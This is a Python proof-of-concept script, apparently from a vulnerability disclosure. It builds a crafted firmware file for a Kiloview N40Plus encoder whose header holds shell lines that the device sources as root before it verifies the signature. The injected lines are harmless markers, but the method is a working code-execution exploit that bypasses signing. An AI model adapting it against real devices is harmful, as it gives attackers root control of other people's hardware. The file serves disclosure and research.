#!/usr/bin/env python3
"""build_poc_emulation.py <out.bin>

Builds the crafted "firmware" that was uploaded to the emulated device in the Emulation Verification
section of README.md (5184 bytes, md5 f27e5da7a20dcd1367de08232e123c4f).

Same header layout as poc/build_header.py, with PRODUCT/OEM matching the device so that upgradeProc.lua
copies the file to the update partition, an all-zero SIGN and 4096 bytes of filler. In place of the single
`touch /tmp/pwned` line it carries five harmless lines that write a marker to the serial console, create
/tmp/pwned in the initramfs and drop /INJECTED_MARKER.txt on the root partition - they are executed by
/usr/bin/process-firmware:91 (`source /tmp/.firmware_header`) as root, BEFORE the kilofirm --sign check
(process-firmware:175). Nothing in this script executes anything by itself.
"""
import sys
HEADER = r"""#>>BEGIN-FIRMWARE-CHECK<<
KILOFIRM="wukong"
FIRMTYPE="firmware"
PRODUCT="N40Plus"
OEM="kiloview"
ALLOW_OEM="kiloview"
VERSION="0.00.00.0000"
BUILD="B06-12 emulation PoC (crafted firmware header)"
CHA="00000000000000000000000000000000"
SIGN="00000000000000000000000000000000"
echo "[B06-12-PoC] injected header code is running inside: $0" > /dev/console
echo "[B06-12-PoC] pid=$$ uid=$(id -u) parent=$(cat /proc/$PPID/comm) pid1=$(cat /proc/1/comm) rootfs=$(awk '$2=="/"{print $1}' /proc/mounts)" > /dev/console
echo "[B06-12-PoC] file being processed: $firmware ($(wc -c < "$firmware") bytes, SIGN=$SIGN)" > /dev/console
touch /tmp/pwned
echo "[B06-12-PoC] marker created in the initramfs: $(ls -l /tmp/pwned)" > /dev/console
mkdir -p /tmp/pwn_mnt && mount -t ext4 /dev/mmcblk0p2 /tmp/pwn_mnt && echo "created by injected firmware-header code BEFORE the signature check - B06-12 emulation PoC" > /tmp/pwn_mnt/INJECTED_MARKER.txt && sync && umount /tmp/pwn_mnt && echo "[B06-12-PoC] persisted /INJECTED_MARKER.txt on the root filesystem (mmcblk0p2)" > /dev/console
#>>END-FIRMWARE-CHECK<<
"""
body = HEADER.encode("ascii")
payload = bytes((i * 7 + 0xB0) % 256 for i in range(4096))       # arbitrary non-zero payload
open(sys.argv[1], "wb").write(body + payload)
print("wrote %s: header %d bytes (%d lines), payload 4096 bytes, total %d bytes" % (sys.argv[1], len(body), body.count(b"\n"), len(body) + len(payload)))
